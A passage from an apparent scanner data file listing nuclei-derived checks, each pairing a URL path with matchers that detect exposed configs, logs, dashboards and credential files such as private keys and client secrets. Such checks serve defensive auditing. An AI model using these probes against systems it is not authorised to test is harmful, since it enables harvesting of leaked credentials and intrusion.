        "description": 'SonarQube - Information Disclosure (ported from nuclei template http/misconfiguration/sonarqube-projects-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"visibility":"public"', '{"organization'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-horizon-unauth', "name": 'Laravel Horizon Dashboard - Unauthenticated',
        "severity": 'medium', "path": '/api/stats',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Horizon Dashboard - Unauthenticated (ported from nuclei template http/misconfiguration/laravel-horizon-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['queueWithMaxRuntime', 'recentJobs'], 'condition': 'or'}],
    },
    {
        "id": 'mailpit-app-info-disclosure', "name": 'Mailpit App - Information Disclosure',
        "severity": 'medium', "path": '/api/v1/messages',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Mailpit App - Information Disclosure (ported from nuclei template http/misconfiguration/mailpit-app-info-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"messages":', '"ID":'], 'condition': 'or'}],
    },
    {
        "id": 'apache-pinot-config', "name": 'Apache Pinot - Exposure',
        "severity": 'medium', "path": '/appconfigs',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache Pinot - Exposure (ported from nuclei template http/exposures/configs/apache-pinot-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"systemConfig"', '"pinotConfig"', '"jvmConfig"'], 'condition': 'or'}],
    },
    {
        "id": 'apollo-adminservice-unauth', "name": 'Apollo Admin Service - Unauthenticated Access',
        "severity": 'medium', "path": '/apps',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apollo Admin Service - Unauthenticated Access (ported from nuclei template http/misconfiguration/apollo-adminservice-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['appId', 'orgName', 'ownerName', 'dataChangeCreatedBy'], 'condition': 'or'}],
    },
    {
        "id": 'azure-instrumentation-key-exposure', "name": 'Azure Instrumentation Key - Exposure',
        "severity": 'medium', "path": '/appsettings.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Azure Instrumentation Key - Exposure (ported from nuclei template http/exposures/tokens/azure/azure-instrumentation-key-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['InstrumentationKey', 'APPINSIGHTS_INSTRUMENTATIONKEY', '<InstrumentationKey>'], 'condition': 'or'}],
    },
    {
        "id": 'appspec-yml-disclosure', "name": 'Appspec YML/YAML - Detect',
        "severity": 'medium', "path": '/appspec.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Appspec YML/YAML - Detect (ported from nuclei template http/exposures/configs/appspec-yml-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['version:', 'files:'], 'condition': 'or'}],
    },
    {
        "id": 'jfrog-artifactory-build-exposure', "name": 'JFrog Artifactory Build - Exposure',
        "severity": 'medium', "path": '/artifactory/api/build',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'JFrog Artifactory Build - Exposure (ported from nuclei template http/exposures/configs/jfrog-artifactory-build-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"builds"', '"uri"', '"lastStarted"', 'application/vnd.org.jfrog'], 'condition': 'or'}],
    },
    {
        "id": 'service-account-credentials', "name": 'Service Account Credentials File Disclosure',
        "severity": 'medium', "path": '/assets/other/service-account-credentials.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Service Account Credentials File Disclosure (ported from nuclei template http/exposures/files/service-account-credentials.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"private_key_id":', '"private_key":'], 'condition': 'or'}],
    },
    {
        "id": 'behat-config', "name": 'Behat Configuration File - Detect',
        "severity": 'medium', "path": '/behat.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Behat Configuration File - Detect (ported from nuclei template http/exposures/configs/behat-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['default:', 'paths:', 'suites:'], 'condition': 'or'}],
    },
    {
        "id": 'bitrix-log-file-disclosure', "name": 'Bitrix Site Manager - Log File Disclosure',
        "severity": 'medium', "path": '/bitrix/modules/updater.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Bitrix Site Manager - Log File Disclosure (ported from nuclei template http/exposures/logs/bitrix-log-file-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['LICENSE_KEY', 'CUpdateClient', 'UPD_SUCCESS', 'UPD_ERROR', 'SUPD_VER', 'bitm_'], 'condition': 'or'}],
    },
    {
        "id": 'cacti-log-exposure', "name": 'Cacti Log - Exposure',
        "severity": 'medium', "path": '/cacti/log/cacti.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Cacti Log - Exposure (ported from nuclei template http/exposures/logs/cacti-log-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SYSTEM STATS'], 'condition': 'or'}],
    },
    {
        "id": 'oracle-cgi-printenv', "name": 'Oracle CGI printenv - Information Disclosure',
        "severity": 'medium', "path": '/cgi-bin/printenv',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Oracle CGI printenv - Information Disclosure (ported from nuclei template http/exposures/configs/oracle-cgi-printenv.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['DOCUMENT_ROOT="'], 'condition': 'or'}],
    },
    {
        "id": 'cgi-printenv', "name": 'Test CGI Script - Detect',
        "severity": 'medium', "path": '/cgi-bin/printenv.pl',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Test CGI Script - Detect (ported from nuclei template http/exposures/configs/cgi-printenv.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['MYSQL_HOME', 'OPENSSL_CONF', 'REMOTE_ADDR', 'SERVER_ADMIN', 'Environment Variables:'], 'condition': 'or'}],
    },
    {
        "id": 'cloud-config', "name": 'Cloud Config File Exposure',
        "severity": 'medium', "path": '/cloud-config.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Cloud Config File Exposure (ported from nuclei template http/exposures/files/cloud-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['ssh_authorized_keys', '#cloud-config'], 'condition': 'or'}],
    },
    {
        "id": 'cobbler-exposed-directory', "name": 'Exposed Cobbler Directories',
        "severity": 'medium', "path": '/cobbler/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Exposed Cobbler Directories (ported from nuclei template http/misconfiguration/cobbler-exposed-directory.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /cobbler', 'Index of /cblr'], 'condition': 'or'}],
    },
    {
        "id": 'apache-hive-config', "name": 'Apache Hive Configuration - Exposure',
        "severity": 'medium', "path": '/conf',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache Hive Configuration - Exposure (ported from nuclei template http/exposures/configs/apache-hive-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['hive.conf.', '<configuration>'], 'condition': 'or'}],
    },
    {
        "id": 'configuration-listing', "name": 'Sensitive Configuration Files Listing - Detect',
        "severity": 'medium', "path": '/config/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Sensitive Configuration Files Listing - Detect (ported from nuclei template http/exposures/configs/configuration-listing.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /config', 'Parent Directory'], 'condition': 'or'}],
    },
    {
        "id": 'rails-secret-token-disclosure', "name": 'Ruby on Rails Secret Token Disclosure',
        "severity": 'medium', "path": '/config/initializers/secret_token.rb',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Ruby on Rails Secret Token Disclosure (ported from nuclei template http/exposures/files/rails-secret-token-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['secret_key_base =', 'config.secret_token ='], 'condition': 'or'}],
    },
    {
        "id": 'pghero-dashboard-exposure', "name": 'PgHero Dashboard Exposure Panel - Detect',
        "severity": 'medium', "path": '/connections',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'PgHero Dashboard Exposure Panel - Detect (ported from nuclei template http/misconfiguration/pghero-dashboard-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>PgHero / Connections</title>'], 'condition': 'or'}],
    },
    {
        "id": 'aem-dump-contentnode', "name": 'AEM Dump Content Node Properties',
        "severity": 'medium', "path": '/content.infinity.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'AEM Dump Content Node Properties (ported from nuclei template http/misconfiguration/aem/aem-dump-contentnode.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"rep:privileges":['], 'condition': 'or'}],
    },
    {
        "id": 'gcloud-credentials', "name": 'Google Cloud Credentials',
        "severity": 'medium', "path": '/credentials.db',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Google Cloud Credentials (ported from nuclei template http/exposures/files/gcloud-credentials.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SQLite', 'client_id'], 'condition': 'or'}],
    },
    {
        "id": 'credentials-json', "name": 'Credentials File Disclosure',
        "severity": 'medium', "path": '/credentials.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Credentials File Disclosure (ported from nuclei template http/exposures/files/credentials-json.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"client_secret":', '"client_id":'], 'condition': 'or'}],
    },
    {
        "id": 'unauth-fastvue-dashboard', "name": 'Fastvue Dashboard Panel - Unauthenticated Detect',
        "severity": 'medium', "path": '/dashboard.aspx',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Fastvue Dashboard Panel - Unauthenticated Detect (ported from nuclei template http/misconfiguration/unauth-fastvue-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Fastvue Sophos Reporter</title>', '<title>Fastvue Reporter for SonicWall</title>'], 'condition': 'or'}],
    },
    {
        "id": 'lightstreamer-dashboard-exposure', "name": 'Lightstreamer Dashboard Exposure',
        "severity": 'medium', "path": '/dashboard/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Lightstreamer Dashboard Exposure (ported from nuclei template http/misconfiguration/lightstreamer-dashboard-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Lightstreamer Monitoring Dashboard', 'performance'], 'condition': 'or'}],
    },
    {
        "id": 'db-xml-file', "name": 'db.xml File - Detect',
        "severity": 'medium', "path": '/db.xml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'db.xml File - Detect (ported from nuclei template http/exposures/files/db-xml-file.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<ServerName>', '<DBPASS>', '<DBtype>'], 'condition': 'or'}],
    },
    {
        "id": 'jboss-seam-debug-page', "name": 'Jboss Seam Debug Page Enabled',
        "severity": 'medium', "path": '/debug.seam',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Jboss Seam Debug Page Enabled (ported from nuclei template http/exposures/logs/jboss-seam-debug-page.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SeamDebugPage', 'org.jboss.seam'], 'condition': 'or'}],
    },
    {
        "id": 'netalertx-dashboard', "name": 'NetAlert X Admin Dashboard - Exposed',
        "severity": 'medium', "path": '/devices.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'NetAlert X Admin Dashboard - Exposed (ported from nuclei template http/misconfiguration/netalertx-dashboard.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>NetAlertX', 'Sign out</a>', 'My Devices'], 'condition': 'or'}],
    },
    {
        "id": 'mfp-unauth-exposure', "name": 'Multi-function Printer - Unauthorized Access',
        "severity": 'medium', "path": '/eSCL/ScannerCapabilities',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Multi-function Printer - Unauthorized Access (ported from nuclei template http/misconfiguration/mfp-unauth-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['xmlns:pwg=', '<scan:ScannerCapabilities'], 'condition': 'or'}],
    },
    {
        "id": 'apache-kyuubi-config', "name": 'Apache Kyuubi - Configuration Exposure',
        "severity": 'medium', "path": '/engine-ui/0.0.0.0:4040/environment/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache Kyuubi - Configuration Exposure (ported from nuclei template http/exposures/configs/apache-kyuubi-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Environment</title>', 'kyuubi'], 'condition': 'or'}],
    },
    {
        "id": 'environment-rb', "name": 'Environment Ruby File Disclosure',
        "severity": 'medium', "path": '/environment.rb',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Environment Ruby File Disclosure (ported from nuclei template http/exposures/files/environment-rb.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['# Load the Rails application.'], 'condition': 'or'}],
    },
    {
        "id": 'aem-acs-common', "name": 'Adobe AEM ACS Common Exposure',
        "severity": 'medium', "path": '/etc/acs-commons/jcr-compare.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Adobe AEM ACS Common Exposure (ported from nuclei template http/misconfiguration/aem/aem-acs-common.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Version Compare | ACS AEM Commons</title>', '<title>Oak Index Manager | ACS AEM Commons</title>', '<title>JCR Compare | ACS AEM Commons</title>', '<title>Workflow Remover | ACS AEM Commons</title>'], 'condition': 'or'}],
    },
    {
        "id": 'forgejo-repo-exposure', "name": 'Forgejo Repositories - Exposure',
        "severity": 'medium', "path": '/explore/repos',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Forgejo Repositories - Exposure (ported from nuclei template http/misconfiguration/forgejo-repo-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Powered by Forgejo', 'Explore</a>', 'Repositories'], 'condition': 'or'}],
    },
    {
        "id": 'teampass-ldap', "name": 'Teampass LDAP Debug Config - Detect',
        "severity": 'medium', "path": '/files/ldap.debug.txt',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Teampass LDAP Debug Config - Detect (ported from nuclei template http/exposures/logs/teampass-ldap.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['base_dn', 'search_base', 'bind_dn', 'bind_passwd'], 'condition': 'or'}],
    },
    {
        "id": 'springboot-gateway', "name": 'Detect Spring Gateway Actuator',
        "severity": 'medium', "path": '/gateway/routes',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Detect Spring Gateway Actuator (ported from nuclei template http/misconfiguration/springboot/springboot-gateway.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['predicate', 'route_id'], 'condition': 'or'}],
    },
    {
        "id": 'google-api-private-key', "name": 'Google Api Private Key',
        "severity": 'medium', "path": '/google-api-private-key.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Google Api Private Key (ported from nuclei template http/exposures/files/google-api-private-key.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['private_key_id', 'private_key'], 'condition': 'or'}],
    },
    {
        "id": 'cacti-guest-access-enabled', "name": 'Cacti - Guest User Access Enabled',
        "severity": 'medium', "path": '/graph_view.php',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Cacti - Guest User Access Enabled (ported from nuclei template http/misconfiguration/cacti-guest-access-enabled.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Tree Mode', 'List Mode', 'Preview Mode', 'Login to Cacti', 'Please enter your Cacti'], 'condition': 'or'}],
    },
    {
        "id": 'haproxy-status', "name": 'HAProxy Statistics Page - Detect',
        "severity": 'medium', "path": '/haproxy-status',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'HAProxy Statistics Page - Detect (ported from nuclei template http/misconfiguration/haproxy-status.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Statistics Report for HAProxy'], 'condition': 'or'}],
    },
    {
        "id": 'hazelcast-management-exposure', "name": 'Hazelcast Management Center - Configuration Exposure',
        "severity": 'medium', "path": '/hazelcast/rest/cluster',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Hazelcast Management Center - Configuration Exposure (ported from nuclei template http/misconfiguration/hazelcast-management-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['memberVersion', 'members'], 'condition': 'or'}],
    },
    {
        "id": 'azure-functions-hostjson-exposure', "name": 'Azure Functions host.json Configuration Exposure',
        "severity": 'medium', "path": '/host.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Azure Functions host.json Configuration Exposure (ported from nuclei template http/exposures/configs/azure-functions-hostjson-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"version"', '"extensionBundle"', '"functionTimeout"', '"logging"', '"extensions"', '"healthMonitor"', '"singleton"', '"concurrency"'], 'condition': 'or'}],
    },
    {
        "id": 'kyan-credential-exposure', "name": 'Kyan Credential - Exposure',
        "severity": 'medium', "path": '/hosts',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Kyan Credential - Exposure (ported from nuclei template http/exposures/configs/kyan-credential-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['UserName=', 'Password='], 'condition': 'or'}],
    },
    {
        "id": 'hp-laserjet-config', "name": 'HP LaserJet Configuration Exposure',
        "severity": 'medium', "path": '/hp/device/this.LCDispatcher?nav=hp.Config',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'HP LaserJet Configuration Exposure (ported from nuclei template http/exposures/configs/hp-laserjet-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Configuration Page', 'Device Configuration', 'set_config_deviceinfo'], 'condition': 'or'}],
    },
    {
        "id": 'oracle-ebs-sqllog-exposure', "name": 'Oracle EBS SQL Log - Exposure',
        "severity": 'medium', "path": '/html/bin/sqlnet.log',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Oracle EBS SQL Log - Exposure (ported from nuclei template http/exposures/logs/oracle-ebs-sqllog-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['DESCRIPTION=', 'USER='], 'condition': 'or'}],
    },
    {
        "id": 'aws-s3-explorer', "name": 'Amazon Web Services S3 Explorer - Detect',
        "severity": 'medium', "path": '/index.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Amazon Web Services S3 Explorer - Detect (ported from nuclei template http/misconfiguration/aws/aws-s3-explorer.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>AWS S3 Explorer</title>'], 'condition': 'or'}],
    },
    {
        "id": 'info-cgi-env-leak', "name": 'info.cgi  Environment Variable - Disclosure',
        "severity": 'medium', "path": '/info.cgi',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'info.cgi  Environment Variable - Disclosure (ported from nuclei template http/misconfiguration/info-cgi-env-leak.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['SERVER_SOFTWARE', 'SERVER_NAME', 'GATEWAY_INTERFACE', 'SERVER_PROTOCOL', 'REQUEST_METHOD', 'QUERY_STRING', 'REMOTE_ADDR', 'HTTP_USER_AGENT'], 'condition': 'or'}],
    },
    {
        "id": 'redmine-issues-exposure', "name": 'Redmine Issues - Exposure',
        "severity": 'medium', "path": '/issues.json',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Redmine Issues - Exposure (ported from nuclei template http/exposures/files/redmine-issues-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"issues":', '"total_count":', '"project":'], 'condition': 'or'}],
    },
    {
        "id": 'kubernetes-kustomization-disclosure', "name": 'Kubernetes Kustomize Configuration - Detect',
        "severity": 'medium', "path": '/kustomization.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Kubernetes Kustomize Configuration - Detect (ported from nuclei template http/exposures/configs/kubernetes-kustomization-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['apiVersion:', 'resources:', 'namespace:', 'commonLabels:', 'Kustomization'], 'condition': 'or'}],
    },
    {
        "id": 'joomla-file-listing', "name": 'Joomla! Database File List',
        "severity": 'medium', "path": '/libraries/joomla/database/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Joomla! Database File List (ported from nuclei template http/exposures/files/joomla-file-listing.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /libraries/joomla/database', 'Parent Directory'], 'condition': 'or'}],
    },
    {
        "id": 'aem-offloading-browser', "name": 'Adobe AEM Offloading Browser',
        "severity": 'medium', "path": '/libs/granite/offloading/content/view.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Adobe AEM Offloading Browser (ported from nuclei template http/misconfiguration/aem/aem-offloading-browser.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Offloading Browser', '>CLUSTER</th>'], 'condition': 'or'}],
    },
    {
        "id": 'aem-security-users', "name": 'Adobe AEM Security Users Exposure',
        "severity": 'medium', "path": '/libs/granite/security/content/useradmin.html',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Adobe AEM Security Users Exposure (ported from nuclei template http/misconfiguration/aem/aem-security-users.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['AEM Security | Users', 'trackingelement="create user"'], 'condition': 'or'}],
    },
    {
        "id": 'sound4-directory-listing', "name": 'SOUND4 Impact/Pulse/First/Eco <=2.x - Information Disclosure',
        "severity": 'medium', "path": '/log/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'SOUND4 Impact/Pulse/First/Eco <=2.x - Information Disclosure (ported from nuclei template http/misconfiguration/sound4-directory-listing.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<title>Index of /log</title>', 'Parent Directory'], 'condition': 'or'}],
    },
    {
        "id": 'zen-cart-log-exposure', "name": 'Zen Cart Log File Exposure',
        "severity": 'medium', "path": '/logs/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Zen Cart Log File Exposure (ported from nuclei template http/exposures/logs/zen-cart-log-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of', 'myDEBUG'], 'condition': 'or'}],
    },
    {
        "id": 'grafana-loki-api-exposure', "name": 'Grafana Loki - Unauthenticated API Access',
        "severity": 'medium', "path": '/loki/api/v1/labels',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Grafana Loki - Unauthenticated API Access (ported from nuclei template http/exposures/apis/grafana-loki-api-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['"status":"success"'], 'condition': 'or'}],
    },
    {
        "id": 'prometheus-metrics-detect', "name": 'Prometheus Metrics - Detect',
        "severity": 'medium', "path": '/metrics',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Prometheus Metrics - Detect (ported from nuclei template http/exposures/configs/prometheus-metrics.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['cpu_seconds_total', 'http_request_duration_seconds', 'process_virtual_memory_bytes', 'process_start_time_seconds', 'lvm_', 'kube', 'namedprocess', 'mysqld'], 'condition': 'or'}],
    },
    {
        "id": 'putty-private-key-disclosure', "name": 'Putty Private Key Disclosure',
        "severity": 'medium', "path": '/my.ppk',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Putty Private Key Disclosure (ported from nuclei template http/exposures/files/putty-private-key-disclosure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['PuTTY-User-Key-File', 'Encryption:'], 'condition': 'or'}],
    },
    {
        "id": 'opcache-status-exposure', "name": 'OPcache Status Page - Detect',
        "severity": 'medium', "path": '/opcache-status/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OPcache Status Page - Detect (ported from nuclei template http/exposures/configs/opcache-status-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['<th>opcache_enabled</th>', '<th>opcache_hit_rate</th>'], 'condition': 'or'}],
    },
    {
        "id": 'opennms-dashboard-exposure', "name": 'OpenNMS Dashboard - Exposure Detection',
        "severity": 'medium', "path": '/opennms/index.jsp',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'OpenNMS Dashboard - Exposure Detection (ported from nuclei template http/misconfiguration/opennms-dashboard-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['OpenNMS Web Console', 'OpenNMS', 'Maps'], 'condition': 'or'}],
    },
    {
        "id": 'redpanda-console', "name": 'Redpanda Console - Exposure',
        "severity": 'medium', "path": '/overview',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Redpanda Console - Exposure (ported from nuclei template http/misconfiguration/redpanda-console.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Redpanda Console'], 'condition': 'or'}],
    },
    {
        "id": 'phinx-config', "name": 'Phinx Configuration Exposure',
        "severity": 'medium', "path": '/phinx.yml',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Phinx Configuration Exposure (ported from nuclei template http/exposures/configs/phinx-config.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['paths:', 'environments:', 'development:'], 'condition': 'or'}],
    },
    {
        "id": 'plesk-stat', "name": 'Webalizer Log Analyzer Configuration - Detect',
        "severity": 'medium', "path": '/plesk-stat/',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Webalizer Log Analyzer Configuration - Detect (ported from nuclei template http/exposures/configs/plesk-stat.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Index of /plesk-stat', 'Parent Directory', 'anon_ftpstat', 'ftpstat', 'webstat-ssl', 'webstat'], 'condition': 'or'}],
    },
    {
        "id": 'exposed-alps-spring', "name": 'Exposed Spring Data REST Application-Level Profile Semantics (ALPS)',
        "severity": 'medium', "path": '/profile',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Exposed Spring Data REST Application-Level Profile Semantics (ALPS) (ported from nuclei template http/exposures/files/exposed-alps-spring.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['_links', '/alps/', 'profile', 'application/hal+json'], 'condition': 'or'}],
    },
    {
        "id": 'firebase-config-exposure', "name": 'Firebase Configuration File - Detect',
        "severity": 'medium', "path": '/public/config.js',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Firebase Configuration File - Detect (ported from nuclei template http/exposures/configs/firebase-config-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['apiKey:', 'authDomain:', 'databaseURL:', 'storageBucket:'], 'condition': 'or'}],
    },
    {
        "id": 'laravel-pulse-unauth', "name": 'Laravel Pulse - Unauthenticated Dashboard Access',
        "severity": 'medium', "path": '/pulse',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Laravel Pulse - Unauthenticated Dashboard Access (ported from nuclei template http/misconfiguration/laravel-pulse-unauth.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['Laravel Pulse', 'livewire'], 'condition': 'or'}],
    },
    {
        "id": 'apache-polaris-metrics-exposure', "name": 'Apache Polaris - Information Disclosure',
        "severity": 'medium', "path": '/q/metrics',
        "matchers_condition": "and", "origin": "nuclei",
        "description": 'Apache Polaris - Information Disclosure (ported from nuclei template http/exposures/configs/apache-polaris-metrics-exposure.yaml)',
        "matchers": [{'type': 'status', 'status': [200]}, {'type': 'word', 'part': 'all', 'words': ['application="Polaris"', 'org.apache.polaris'], 'condition': 'or'}],
    },
    {
        "id": 'redis-config', "name": 'Redis Configuration File - Detect',
        "severity": 'medium', "path": '/redis.conf',
        "matchers_condition": "and", "origin": "nuclei",
